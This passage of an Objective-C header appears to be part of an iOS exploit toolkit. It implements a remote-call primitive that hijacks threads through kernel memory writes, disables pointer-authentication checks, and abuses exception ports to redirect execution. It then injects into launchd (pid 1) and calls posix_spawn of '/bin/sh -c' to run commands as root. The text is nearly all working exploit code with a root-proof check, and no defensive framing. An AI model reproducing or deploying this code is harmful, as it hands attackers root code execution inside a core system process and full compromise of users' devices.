    }
    if (!TerminusRCClearInMachException(s->thread)) {
        TerminusProgress(@"APP rc stop: clear TH_IN_MACH_EXCEPTION failed");
        return;
    }
    TerminusThreadState st = TerminusRCThreadStateFromSaved(&s->original);
    // Return from mach_msg as if the receive completed with the wake message.
    st.x[0] = 0;
    TerminusRCReplyRaw(&s->pending, &st);
    s->havePending = NO;
    TerminusProgress([NSString stringWithFormat:
        @"APP rc stop: restored pc=0x%llx sp=0x%llx", st.pc, st.sp]);
}

// Enter the target thread: disable user JOP (raw state accepted), install the
// exception action, patch the blocked thread's saved state to run firstFn once
// and return to the unmapped 0x401.  The wake block must make the thread return
// from its blocking syscall.
static BOOL TerminusRCSessionBegin(TerminusRCSession *s, uint64_t thread, uint64_t tro,
                                   uint64_t task, uint64_t firstFn, TerminusRCWakeBlock wake,
                                   int timeoutMs, NSString **detail)
{
    memset(s, 0, sizeof(*s));
    s->thread = thread;
    s->tro = tro;
    s->task = task;
    s->exPort = TerminusRCCreateExceptionPort();
    if (!s->exPort) {
        if (detail) *detail = @"exPort failed";
        return NO;
    }
    uint64_t origFlagsQword = 0;
    if (!TerminusRCDisableUserJop(thread, &origFlagsQword)) {
        if (detail) *detail = @"disable user jop failed";
        return NO;
    }
    s->jopOrigQword = origFlagsQword;
    s->jopChanged = YES;

    uint64_t stateAddr = 0;
    TerminusSavedState64 orig;
    memset(&orig, 0, sizeof(orig));
    NSString *why = nil;
    if (!TerminusRCSavedStateRead(thread, &stateAddr, &orig, &why)) {
        if (detail) *detail = why ?: @"saved state read failed";
        return NO;
    }
    s->stateAddr = stateAddr;
    s->original = orig;
    s->haveOriginal = YES;
    TerminusProgress([NSString stringWithFormat:
        @"APP rc state addr=0x%llx pc=0x%llx lr=0x%llx sp=0x%llx x0=0x%llx x16=0x%llx cpsr=0x%x",
        stateAddr, orig.pc, orig.lr, orig.sp, orig.x[0], orig.x[16], orig.cpsr]);

    if (!TerminusRCInstallActions(thread, tro, s->exPort)) {
        if (detail) *detail = @"install actions failed";
        return NO;
    }
    s->actionsInstalled = YES;

    // Only sp (not in the jophash) is changed: point it at the unmapped first
    // page so the first stack use after the wake faults on our exception port.
    const uint64_t badSp = 0x40;
    if (!TerminusRCSavedStateWrite64(stateAddr, offsetof(TerminusSavedState64, sp), badSp)) {
        if (detail) *detail = @"sp patch failed";
        return NO;
    }
    TerminusProgress([NSString stringWithFormat:
        @"APP rc state sp patched sp=0x%llx keep pc=0x%llx lr=0x%llx",
        badSp, orig.pc, orig.lr]);

    if (wake) wake();

    TerminusExceptionMessage exc;
    if (!TerminusRCWaitException(s->exPort, &exc, timeoutMs)) {
        TerminusRCSavedStateWrite64(stateAddr, offsetof(TerminusSavedState64, sp), orig.sp);
        if (detail) *detail = @"no exception after wake";
        return NO;
    }
    BOOL entryFault = (exc.exception == TRC_EXC_BAD_ACCESS_TYPE) &&
                      (exc.state.pc != 0) && (exc.state.pc >> 40) == 0 &&
                      ((exc.state.pc & 0xFFFFFFFFFFULL) != TRC_FAKE_LR);
    TerminusProgress([NSString stringWithFormat:
        @"APP rc entry fault exc=%u pc=0x%llx sp=0x%llx lr=0x%llx ok=%d",
        exc.exception, exc.state.pc, exc.state.sp, exc.state.lr, entryFault]);
    if (!entryFault) {
        if (TerminusRCClearInMachException(thread)) {
            TerminusThreadState rst = TerminusRCThreadStateFromSaved(&orig);
            rst.x[0] = 0;
            TerminusRCReplyRaw(&exc, &rst);
        }
        if (detail) {
            *detail = [NSString stringWithFormat:@"unexpected entry fault %u pc=0x%llx sp=0x%llx",
                exc.exception, exc.state.pc, exc.state.sp];
        }
        return NO;
    }

    // Reply with the full state; the kernel re-signs pc/lr/cpsr/x16/x17.
    TerminusThreadState st = exc.state;
    st.pc = firstFn;
    st.lr = TRC_FAKE_LR;
    st.sp = orig.sp;
    st.fp = orig.fp;
    st.x[0] = 0;
    st.flags = 0;
    if (!TerminusRCClearInMachException(thread)) {
        if (detail) *detail = @"clear TH_IN_MACH_EXCEPTION failed";
        return NO;
    }
    TerminusRCReplyRaw(&exc, &st);
    TerminusProgress([NSString stringWithFormat:
        @"APP rc entry reply sent pc=0x%llx lr=0x%llx sp=0x%llx",
        st.pc, st.lr, st.sp]);

    TerminusExceptionMessage exc2;
    if (!TerminusRCWaitException(s->exPort, &exc2, timeoutMs)) {
        if (detail) *detail = @"no exception after entry reply";
        return NO;
    }
    BOOL clean = ((exc2.state.pc & 0xFFFFFFFFFFULL) == TRC_FAKE_LR) &&
                 (exc2.exception == TRC_EXC_BAD_ACCESS_TYPE);
    TerminusProgress([NSString stringWithFormat:
        @"APP rc entry exception=%u pc=0x%llx x0=0x%llx clean=%d",
        exc2.exception, exc2.state.pc, exc2.state.x[0], clean]);
    if (!clean) {
        if (TerminusRCClearInMachException(thread)) {
            TerminusThreadState rst = TerminusRCThreadStateFromSaved(&orig);
            rst.x[0] = 0;
            TerminusRCReplyRaw(&exc2, &rst);
        }
        if (detail) {
            *detail = [NSString stringWithFormat:@"unexpected exception %u pc=0x%llx x0=0x%llx",
                exc2.exception, exc2.state.pc, exc2.state.x[0]];
        }
        return NO;
    }
    s->pending = exc2;
    s->havePending = YES;
    return YES;
}

static uint64_t TerminusRCSessionCall(TerminusRCSession *s, uint64_t fn, const uint64_t *args,
                                      int nargs, const uint64_t *data19, int ndata,
                                      int timeoutMs, BOOL *cleanOut)
{
    if (cleanOut) *cleanOut = NO;
    if (!s || !s->exPort) return 0;
    if (!s->havePending) {
        if (!TerminusRCWaitException(s->exPort, &s->pending, timeoutMs)) {
            TerminusProgress(@"APP rc call: no pending exception");
            return 0;
        }
        s->havePending = YES;
    }
    TerminusExceptionMessage exc = s->pending;
    s->havePending = NO;
    TerminusThreadState st = exc.state;
    for (int i = 0; i < nargs && i < 8; i++) st.x[i] = args[i];
    for (int i = 0; i < ndata && i < 10; i++) st.x[19 + i] = data19[i];
    st.pc = fn;
    st.lr = TRC_FAKE_LR;
    st.flags = 0;
    if (!TerminusRCClearInMachException(s->thread)) {
        TerminusProgress([NSString stringWithFormat:
            @"APP rc call: clear TH_IN_MACH_EXCEPTION failed fn=0x%llx", fn]);
        return 0;
    }
    TerminusRCReplyRaw(&exc, &st);
    TerminusExceptionMessage exc2;
    if (!TerminusRCWaitException(s->exPort, &exc2, timeoutMs)) {
        TerminusProgress([NSString stringWithFormat:@"APP rc call: no return fault fn=0x%llx", fn]);
        return 0;
    }
    s->pending = exc2;
    s->havePending = YES;
    s->callCount++;
    BOOL clean = ((exc2.state.pc & 0xFFFFFFFFFFULL) == TRC_FAKE_LR) &&
                 (exc2.exception == TRC_EXC_BAD_ACCESS_TYPE);
    if (cleanOut) *cleanOut = clean;
    TerminusProgress([NSString stringWithFormat:
        @"APP rc call #%d fn=0x%llx ret=0x%llx pc=0x%llx clean=%d",
        s->callCount, fn, exc2.state.x[0], exc2.state.pc, clean]);
    return exc2.state.x[0];
}

static void TerminusRCDropSessionPort(TerminusRCSession *s)
{
    if (!s) return;
    if (s->exPort != MACH_PORT_NULL && !s->actionsInstalled) {
        mach_port_destruct(mach_task_self(), s->exPort, 0, 0);
    }
    s->exPort = MACH_PORT_NULL;
}

static void *TerminusRCTestThreadMain(void *arg)
{
    (void)arg;
    uint8_t *buf = calloc(1, 0x100);
    if (buf) {
        while (1) {
            mach_msg((mach_msg_header_t *)buf, MACH_RCV_MSG, 0, 0x100,
                     gTerminusRCTestPort, MACH_MSG_TIMEOUT_NONE, MACH_PORT_NULL);
            if (__atomic_load_n(&gTerminusRCTestStop, __ATOMIC_SEQ_CST)) break;
        }
        free(buf);
    }
    return NULL;
}

// Dry run on a thread of our own task: trojan install, saved-state entry,
// exception call loop, TH_IN_MACH_EXCEPTION clear and setjmp data planting.
static BOOL TerminusRCRunSelfTest(NSString **detail)
{
    TerminusProgress(@"APP rc selftest begin");
    *detail = @"";
    uint64_t getpidFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "getpid");
    uint64_t getuidFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "getuid");
    uint64_t mallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
    uint64_t setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setjmp");
    if (!setjmpFn) setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "_setjmp");
    if (!getpidFn || !getuidFn || !mallocFn || !setjmpFn) {
        *detail = @"dlsym failed";
        return NO;
    }

    mach_port_t rcvPort = MACH_PORT_NULL;
    kern_return_t kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &rcvPort);
    if (kr == KERN_SUCCESS) {
        kr = mach_port_insert_right(mach_task_self(), rcvPort, rcvPort, MACH_MSG_TYPE_MAKE_SEND);
    }
    if (kr != KERN_SUCCESS) {
        *detail = [NSString stringWithFormat:@"rcv port failed kr=0x%x", kr];
        return NO;
    }
    gTerminusRCTestPort = rcvPort;
    __atomic_store_n(&gTerminusRCTestStop, 0, __ATOMIC_SEQ_CST);

    pthread_t pt = NULL;
    if (pthread_create(&pt, NULL, TerminusRCTestThreadMain, NULL) != 0) {
        *detail = @"pthread_create failed";
        return NO;
    }
    pthread_detach(pt);
    usleep(150000);
    mach_port_t tport = pthread_mach_thread_np(pt);
    uint64_t kthread = tport ? TerminusRCThreadByPort(tport) : 0;
    uint64_t tro = kthread ? TerminusRCTroOf(kthread) : 0;
    TerminusProgress([NSString stringWithFormat:
        @"APP rc selftest thread=0x%llx tro=0x%llx port=0x%x", kthread, tro, tport]);
    if (!kthread || !tro) {
        *detail = @"test thread resolve failed";
        __atomic_store_n(&gTerminusRCTestStop, 1, __ATOMIC_SEQ_CST);
        TerminusRCSendEmptyMessage(rcvPort, 0x54524331);
        return NO;
    }

    TerminusRCSession s;
    memset(&s, 0, sizeof(s));
    mach_port_t bRcv = rcvPort;
    BOOL began = TerminusRCSessionBegin(&s, kthread, tro, task_self(), getpidFn, ^{
        TerminusRCSendEmptyMessage(bRcv, 0x54524331);
        TerminusProgress(@"APP rc selftest wake sent");
    }, 3000, detail);
    if (!began) {
        TerminusProgress([NSString stringWithFormat:@"APP rc selftest FAIL begin: %@", *detail]);
        TerminusRCRestoreJop(&s);
        TerminusRCDropSessionPort(&s);
        __atomic_store_n(&gTerminusRCTestStop, 1, __ATOMIC_SEQ_CST);
        TerminusRCSendEmptyMessage(rcvPort, 0x54524331);
        return NO;
    }

    uint64_t pidSeen = s.pending.state.x[0];
    uint64_t pidWant = (uint64_t)getpid();
    BOOL ok = (pidSeen == pidWant);
    TerminusProgress([NSString stringWithFormat:
        @"APP rc selftest entry pid=0x%llx want=0x%llx ok=%d", pidSeen, pidWant, ok]);

    BOOL clean = NO;
    if (ok) {
        uint64_t uidSeen = TerminusRCSessionCall(&s, getuidFn, NULL, 0, NULL, 0, 4000, &clean);
        uint64_t uidWant = (uint64_t)getuid();
        ok = clean && (uidSeen == uidWant);
        TerminusProgress([NSString stringWithFormat:
            @"APP rc selftest getuid=0x%llx want=0x%llx clean=%d ok=%d", uidSeen, uidWant, clean, ok]);
    }

    uint64_t sbuf = 0;
    if (ok) {
        sbuf = TerminusRCSessionCall(&s, mallocFn, (uint64_t[]){0x100}, 1, NULL, 0, 4000, &clean);
        ok = clean && sbuf != 0 && (sbuf >> 48) == 0 && (sbuf & 0xf) == 0;
        TerminusProgress([NSString stringWithFormat:
            @"APP rc selftest malloc=0x%llx clean=%d ok=%d", sbuf, clean, ok]);
    }

    if (ok) {
        uint64_t marker[10] = {
            0x1111111111111111ULL, 0x2222222222222222ULL, 0x3333333333333333ULL,
            0x4444444444444444ULL, 0x5555555555555555ULL, 0x6666666666666666ULL,
            0x7777777777777777ULL, 0x8888888888888888ULL, 0x9999999999999999ULL,
            0xaaaaaaaaaaaaaaaaULL
        };
        uint64_t ret = TerminusRCSessionCall(&s, setjmpFn, (uint64_t[]){sbuf}, 1,
                                             marker, 10, 4000, &clean);
        uint64_t back[5] = {0};
        memcpy(back, (void *)(uintptr_t)sbuf, sizeof(back));
        BOOL match = (back[0] == marker[0] && back[1] == marker[1] &&
                      back[2] == marker[2] && back[3] == marker[3] &&
                      back[4] == marker[4]);
        TerminusProgress([NSString stringWithFormat:
            @"APP rc selftest setjmp ret=0x%llx clean=%d back0=0x%llx back1=0x%llx back4=0x%llx match=%d",
            ret, clean, back[0], back[1], back[4], match]);
        ok = clean && match;
    }

    TerminusRCSessionStop(&s);
    TerminusRCRestoreJop(&s);
    TerminusRCDropSessionPort(&s);

    __atomic_store_n(&gTerminusRCTestStop, 1, __ATOMIC_SEQ_CST);
    TerminusRCSendEmptyMessage(rcvPort, 0x54524332);
    usleep(200000);
    if (sbuf) free((void *)(uintptr_t)sbuf);
    if (!ok) *detail = @"selftest check failed";
    TerminusProgress([NSString stringWithFormat:@"APP rc selftest %@", ok ? @"PASS" : @"FAIL"]);
    return ok;
}

static void *TerminusRCWakeThreadMain(void *arg)
{
    (void)arg;
    mach_port_t bp = MACH_PORT_NULL;
    if (task_get_special_port(mach_task_self(), TASK_BOOTSTRAP_PORT, &bp) != KERN_SUCCESS ||
        !MACH_PORT_VALID(bp)) {
        TerminusProgress(@"APP rc wake: no bootstrap port");
        return NULL;
    }
    int count = 0;
    while (!__atomic_load_n(&gTerminusRCWakeStop, __ATOMIC_SEQ_CST)) {
        mach_port_t sp = MACH_PORT_NULL;
        kern_return_t lkr = bootstrap_look_up(bp, "com.apple.springboard", &sp);
        if (lkr == KERN_SUCCESS && MACH_PORT_VALID(sp)) {
            mach_port_deallocate(mach_task_self(), sp);
        }
        count++;
        if (count <= 3) {
            TerminusProgress([NSString stringWithFormat:@"APP rc wake lookup #%d kr=0x%x", count, lkr]);
        }
        usleep(120000);
    }
    mach_port_deallocate(mach_task_self(), bp);
    return NULL;
}

static BOOL TerminusRCLaunchdPayload(TerminusRCSession *s, NSString **detail)
{
    uint64_t mallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
    uint64_t setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setjmp");
    if (!setjmpFn) setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "_setjmp");
    uint64_t posixSpawnFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "posix_spawn");
    char ***environAddr = _NSGetEnviron();
    if (!mallocFn || !setjmpFn || !posixSpawnFn || !environAddr) {
        *detail = @"payload dlsym failed";
        return NO;
    }

    BOOL clean = NO;
    uint64_t buf = TerminusRCSessionCall(s, mallocFn, (uint64_t[]){0x400}, 1,
                                         NULL, 0, 5000, &clean);
    TerminusProgress([NSString stringWithFormat:
        @"APP rc payload malloc=0x%llx clean=%d", buf, clean]);
    if (!clean || !buf || (buf >> 48) != 0) {
        *detail = [NSString stringWithFormat:@"remote malloc failed buf=0x%llx clean=%d", buf, clean];
        return NO;
    }

    NSString *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    if (!docs.length) {
        *detail = @"no Documents dir";
        return NO;
    }
    NSString *proofPath = [docs stringByAppendingPathComponent:@"t.txt"];
    [[NSFileManager defaultManager] removeItemAtPath:proofPath error:nil];
    NSString *script = [NSString stringWithFormat:@"cd %@;id>t.txt;ls />>t.txt", docs];

    char table[0x400];
    memset(table, 0, sizeof(table));
    size_t len = 0;
    size_t pathOff = len;
    strcpy(table + len, "/bin/sh");
    len += 8;
    size_t dashOff = len;
    strcpy(table + len, "-c");
    len += 3;
    const char *cs = script.UTF8String;
    size_t slen = strlen(cs) + 1;
    size_t scriptOff = len;
    if (!cs || len + slen + 0x40 > sizeof(table)) {
        *detail = @"script table overflow";
        return NO;
    }
    memcpy(table + len, cs, slen);
    len += slen;
    size_t argvOff = (len + 7) & ~(size_t)7;
    uint64_t argv[4] = { buf + pathOff, buf + dashOff, buf + scriptOff, 0 };
    if (argvOff + sizeof(argv) > sizeof(table)) {
        *detail = @"argv table overflow";
        return NO;
    }
    memcpy(table + argvOff, argv, sizeof(argv));
    len = argvOff + sizeof(argv);
    int spills = (int)((len + TRC_SPILL_BYTES - 1) / TRC_SPILL_BYTES);
    TerminusProgress([NSString stringWithFormat:
        @"APP rc payload table=%zu spills=%d scriptOff=%zu argvOff=%zu script=%@",
        len, spills, scriptOff, argvOff, script]);
    if (spills < 1 || spills > 4) {
        *detail = @"bad spill count";
        return NO;
    }
    for (int i = 0; i < spills; i++) {
        uint64_t data[10] = {0};
        size_t chunk = len - (size_t)i * TRC_SPILL_BYTES;
        if (chunk > TRC_SPILL_BYTES) chunk = TRC_SPILL_BYTES;
        memcpy(data, table + (size_t)i * TRC_SPILL_BYTES, chunk);
        uint64_t ret = TerminusRCSessionCall(s, setjmpFn,
            (uint64_t[]){ buf + (uint64_t)i * TRC_SPILL_STRIDE }, 1,
            data, 10, 5000, &clean);
        TerminusProgress([NSString stringWithFormat:
            @"APP rc payload setjmp[%d] ret=0x%llx clean=%d", i, ret, clean]);
        if (!clean) {
            *detail = @"setjmp call failed";
            return NO;
        }
    }

    uint64_t spawnArgs[6] = {
        buf + 0x200, buf + pathOff, 0, 0, buf + argvOff,
        (uint64_t)(uintptr_t)environAddr
    };
    uint64_t ret = TerminusRCSessionCall(s, posixSpawnFn, spawnArgs, 6, NULL, 0, 8000, &clean);
    TerminusProgress([NSString stringWithFormat:
        @"APP rc payload posix_spawn ret=%llu clean=%d", ret, clean]);
    if (!clean || ret != 0) {
        *detail = [NSString stringWithFormat:@"posix_spawn ret=%llu clean=%d", ret, clean];
        return NO;
    }

    NSString *proof = nil;
    for (int i = 0; i < 15 && !proof.length; i++) {
        usleep(200000);
        proof = [NSString stringWithContentsOfFile:proofPath encoding:NSUTF8StringEncoding error:nil];
    }
    NSString *flat = proof ? [proof stringByReplacingOccurrencesOfString:@"\n" withString:@" | "] : @"";
    if (flat.length > 260) flat = [flat substringToIndex:260];
    TerminusProgress([NSString stringWithFormat:
        @"APP rc payload proof_len=%lu proof=%@", (unsigned long)proof.length, flat]);
    BOOL rootLine = NO;
    for (NSString *line in [proof componentsSeparatedByString:@"\n"]) {
        if ([line containsString:@"uid=0(root)"]) { rootLine = YES; break; }
    }
    if (!proof.length || !rootLine) {
        *detail = [NSString stringWithFormat:@"no root proof (len=%lu)", (unsigned long)proof.length];
        return NO;
    }
    *detail = [NSString stringWithFormat:@"launchd root shell wrote Documents/t.txt (%lu bytes, uid=0)",
               (unsigned long)proof.length];
    return YES;
}

static BOOL TerminusRCRunLaunchd(uint64_t launchdProc, uint64_t launchdTask, NSString **detail)
{
    TerminusProgress(@"APP rc launchd begin");
    *detail = @"";
    uint32_t lpid = 0;
    BOOL havePid = launchdProc &&
        TerminusCheckedRead(launchdProc + koffsetof(proc, pid), &lpid, 4);
    uint64_t getpidFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "getpid");
    TerminusProgress([NSString stringWithFormat:
        @"APP rc launchd pid=%u havePid=%d task=0x%llx getpid=0x%llx",
        lpid, havePid, launchdTask, getpidFn]);
    if (!launchdTask || !havePid || lpid != 1 || !getpidFn) {
        *detail = @"bad launchd task or symbols";
        return NO;
    }

    uint64_t threads[8] = {0};
    int n = TerminusRCTaskThreads(launchdTask, threads, 8);
    BOOL tOK[8] = {0};
    BOOL tMach[8] = {0};
    for (int i = 0; i < n; i++) {
        uint64_t t = threads[i];
        uint64_t tro = t ? TerminusRCTroOf(t) : 0;
        uint64_t flags = t ? TerminusRCRead64(t + TRC_THREAD_MACHINE_FLAGS) : 0;
        uint64_t cpu = t ? TerminusRCRead64(t + TRC_THREAD_CPU_DATA_OFF) : 0;
        uint64_t ssAddr = 0;
        TerminusSavedState64 ss;
        memset(&ss, 0, sizeof(ss));
        NSString *why = nil;
        BOOL ssOK = t ? TerminusRCSavedStateRead(t, &ssAddr, &ss, &why) : NO;
        TerminusProgress([NSString stringWithFormat:
            @"APP rc lthread n=%d t=0x%llx tro=0x%llx state=%d addr=0x%llx pc=0x%llx lr=0x%llx sp=0x%llx x0=0x%llx x4=0x%llx x16=0x%llx cpsr=0x%x cpu=0x%llx flags=0x%llx",
            i, t, tro, ssOK, ssAddr, ss.pc, ss.lr, ss.sp, ss.x[0], ss.x[4],
            ss.x[16], ss.cpsr, cpu, flags]);
        if (t && tro && ssOK) {
            tOK[i] = YES;
            tMach[i] = (ss.x[16] == TRC_MACH_MSG2_TRAP_X16 ||
                        ss.x[16] == TRC_MACH_MSG_TRAP_X16);
        }
    }
    int order[8];
    int nOrder = 0;
    // Prefer threads blocked in mach_msg; main thread (index 0) first.
    for (int pass = 0; pass < 4; pass++) {
        for (int i = 0; i < n && nOrder < 2; i++) {
            if (!tOK[i]) continue;
            BOOL isMain = (i == 0);
            if (pass == 0 && !(isMain && tMach[i])) continue;
            if (pass == 1 && !(!isMain && tMach[i])) continue;
            if (pass == 2 && !(isMain && !tMach[i])) continue;
            if (pass == 3 && !(!isMain && !tMach[i])) continue;
            BOOL dup = NO;
            for (int j = 0; j < nOrder; j++) if (order[j] == i) dup = YES;
            if (!dup) order[nOrder++] = i;
        }
    }
    TerminusProgress([NSString stringWithFormat:
        @"APP rc launchd threads=%d candidates=%d first=%d", n, nOrder,
        nOrder ? order[0] : -1]);
    if (nOrder == 0) {
        *detail = @"no usable launchd thread";
        return NO;
    }

    for (int a = 0; a < nOrder; a++) {
        int idx = order[a];
        uint64_t t = threads[idx];
        uint64_t tro = TerminusRCTroOf(t);
        TerminusProgress([NSString stringWithFormat:
            @"APP rc launchd attempt=%d idx=%d t=0x%llx tro=0x%llx", a, idx, t, tro]);
        __atomic_store_n(&gTerminusRCWakeStop, 0, __ATOMIC_SEQ_CST);
        TerminusRCSession s;
        memset(&s, 0, sizeof(s));
        NSString *why = nil;
        BOOL began = TerminusRCSessionBegin(&s, t, tro, launchdTask, getpidFn, ^{
            pthread_t wt = NULL;
            if (pthread_create(&wt, NULL, TerminusRCWakeThreadMain, NULL) == 0) {
                pthread_detach(wt);
                TerminusProgress(@"APP rc launchd wake thread started");
            } else {
                TerminusProgress(@"APP rc launchd wake thread failed");
            }
        }, 4000, &why);
        if (!began) {
            TerminusProgress([NSString stringWithFormat:
                @"APP rc launchd attempt=%d begin failed: %@", a, why]);
            TerminusRCRestoreJop(&s);
            TerminusRCDropSessionPort(&s);
            __atomic_store_n(&gTerminusRCWakeStop, 1, __ATOMIC_SEQ_CST);
            continue;
        }
        uint64_t pidSeen = s.pending.state.x[0];
        TerminusProgress([NSString stringWithFormat:
            @"APP rc launchd attempt=%d entry pid=0x%llx pc=0x%llx", a, pidSeen, s.pending.state.pc]);
        if (pidSeen != 1) {
            TerminusRCSessionStop(&s);
            TerminusRCRestoreJop(&s);
            TerminusRCDropSessionPort(&s);
            __atomic_store_n(&gTerminusRCWakeStop, 1, __ATOMIC_SEQ_CST);
            *detail = [NSString stringWithFormat:@"entry pid mismatch 0x%llx on thread %d", pidSeen, idx];
            continue;
        }
        TerminusProgress(@"APP rc launchd entered pid=1 context");
        BOOL ok = TerminusRCLaunchdPayload(&s, detail);
        TerminusRCSessionStop(&s);
        TerminusRCRestoreJop(&s);
        TerminusRCDropSessionPort(&s);
        __atomic_store_n(&gTerminusRCWakeStop, 1, __ATOMIC_SEQ_CST);
        usleep(200000);
        TerminusProgress([NSString stringWithFormat:@"APP rc launchd payload %@", ok ? @"PASS" : @"FAIL"]);
        return ok;
    }
    if (!*detail || !(*detail).length) *detail = @"no launchd thread accepted the entry";
    return NO;
}

static BOOL TerminusRunWritableRemoteCall(uint64_t launchdProc, uint64_t launchdTask, NSString **detail)
{
    NSString *why = nil;
    if (!TerminusRCRunSelfTest(&why)) {
        *detail = [NSString stringWithFormat:@"selftest failed: %@", why ?: @"unknown"];
        return NO;
    }
    if (!TerminusRCRunLaunchd(launchdProc, launchdTask, &why)) {
        *detail = [NSString stringWithFormat:@"launchd RemoteCall failed: %@", why ?: @"unknown"];
        return NO;
    }
    *detail = why.length ? why : @"ok";
    return YES;
}

#endif /* DOTERMINUS_REMOTE_CALL_H */
